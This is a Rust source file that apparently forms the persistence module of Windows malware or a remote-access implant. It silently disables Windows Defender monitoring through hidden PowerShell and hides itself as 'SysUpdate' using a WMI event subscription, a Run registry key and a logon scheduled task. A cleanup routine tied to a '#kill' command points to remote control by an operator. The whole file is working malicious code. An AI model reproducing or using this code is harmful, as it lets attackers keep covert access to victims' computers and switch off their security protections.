// language: Rust, file: src/features/persist.rs
// persistence: admin path (WMI) + non-admin fallbacks (Run key + scheduled task)
use std::process::Command;
use std::ffi::CString;
use windows::core::PCWSTR;
use windows::Win32::System::Registry::{
    RegOpenKeyExW, RegSetValueExW, RegDeleteValueW, RegCloseKey,
    HKEY_CURRENT_USER, KEY_SET_VALUE, REG_SZ,
};
use windows::Win32::System::Threading::GetCurrentProcessId;

fn is_admin() -> bool {
    let out = Command::new("cmd.exe")
        .args(["/C", "net session >nul 2>&1 && echo ADMIN || echo NO"])
        .output();
    match out {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    }
}

// entry point — tries admin path first, fallbacks for non-admin
pub fn setup_persistence() {
    if is_admin() {
        disable_defender();
        setup_wmi_persistence();        // stealthiest, admin-only
    } else {
        setup_run_key();                // HKCU, no admin, always works
        setup_scheduled_task_user();    // secondary fallback
    }
}

pub fn disable_defender() {
    if !is_admin() { return; }
    let ps_script = r#"
        try {
            Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;
        } catch {}
    "#;
    let _ = Command::new("powershell")
        .args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", ps_script])
        .spawn();
}

// === admin: WMI event subscription ===
pub fn setup_wmi_persistence() {
    if !is_admin() { return; }
    let exe_path = std::env::current_exe().unwrap_or_default();
    let path_str = exe_path.to_str().unwrap_or_default().replace('\'', "''");
    let ps_script = format!(
        r#"
        try {{
            $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 120 AND TargetInstance.SystemUpTime < 180"}}
            $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{{Name="SysUpdate"; CommandLineTemplate='{path}'}}
            Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
        }} catch {{}}
        "#,
        path = path_str
    );
    let _ = Command::new("powershell")
        .args(["-WindowStyle", "Hidden", "-NoProfile", "-Command", &ps_script])
        .spawn();
}

// === non-admin fallback 1: HKCU Run key ===
//   HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SysUpdate = exe path
//   visible in autoruns but not in Task Manager startup tab without digging
pub fn setup_run_key() {
    let exe = std::env::current_exe().unwrap_or_default();
    let path_str = exe.to_str().unwrap_or_default();
    let subkey_w: Vec<u16> = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        .encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = "SysUpdate".encode_utf16().chain(std::iter::once(0)).collect();
    let value_w: Vec<u16> = path_str.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(subkey_w.as_ptr()),
            0,
            KEY_SET_VALUE,
            &mut hkey,
        ).is_ok() {
            let _ = RegSetValueExW(
                hkey,
                PCWSTR(valname_w.as_ptr()),
                0,
                REG_SZ,
                Some(value_w.as_ptr() as *const u8),
                (value_w.len() * 2) as u32,
            );
            let _ = RegCloseKey(hkey);
        }
    }
}

// === non-admin fallback 2: scheduled task on logon, limited rights ===
pub fn setup_scheduled_task_user() {
    let exe = std::env::current_exe().unwrap_or_default();
    let path_str = exe.to_str().unwrap_or_default();
    let cmd = format!(
        "schtasks /create /tn \"SysUpdate\" /tr \"\\\"{}\\\"\" /sc onlogon /rl limited /f",
        path_str
    );
    let _ = Command::new("cmd.exe").args(["/C", &cmd]).spawn();
}

// === cleanup for #kill command — remove ALL persistence markers ===
pub fn cleanup_all() {
    // 1. remove WMI subscription (admin path)
    let ps = r#"
        try {
            Get-WmiObject __EventFilter -Namespace root\subscription -Filter "Name='SysUpdate'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject CommandLineEventConsumer -Namespace root\subscription -Filter "Name='SysUpdate'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject __FilterToConsumerBinding -Namespace root\subscription -ErrorAction SilentlyContinue | Where-Object { $_.Filter.Name -eq 'SysUpdate' } | Remove-WmiObject -ErrorAction SilentlyContinue
        } catch {}
    "#;
    let _ = Command::new("powershell")
        .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command", ps])
        .output();

    // 2. remove Run key value
    let subkey_w: Vec<u16> = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        .encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = "SysUpdate".encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(subkey_w.as_ptr()),
            0,
            KEY_SET_VALUE,
            &mut hkey,
        ).is_ok() {
            let _ = RegDeleteValueW(hkey, PCWSTR(valname_w.as_ptr()));
            let _ = RegCloseKey(hkey);
        }
    }

    // 3. remove scheduled task
    let _ = Command::new("cmd.exe")
        .args(["/C", "schtasks /delete /tn \"SysUpdate\" /f"])
        .output();
}
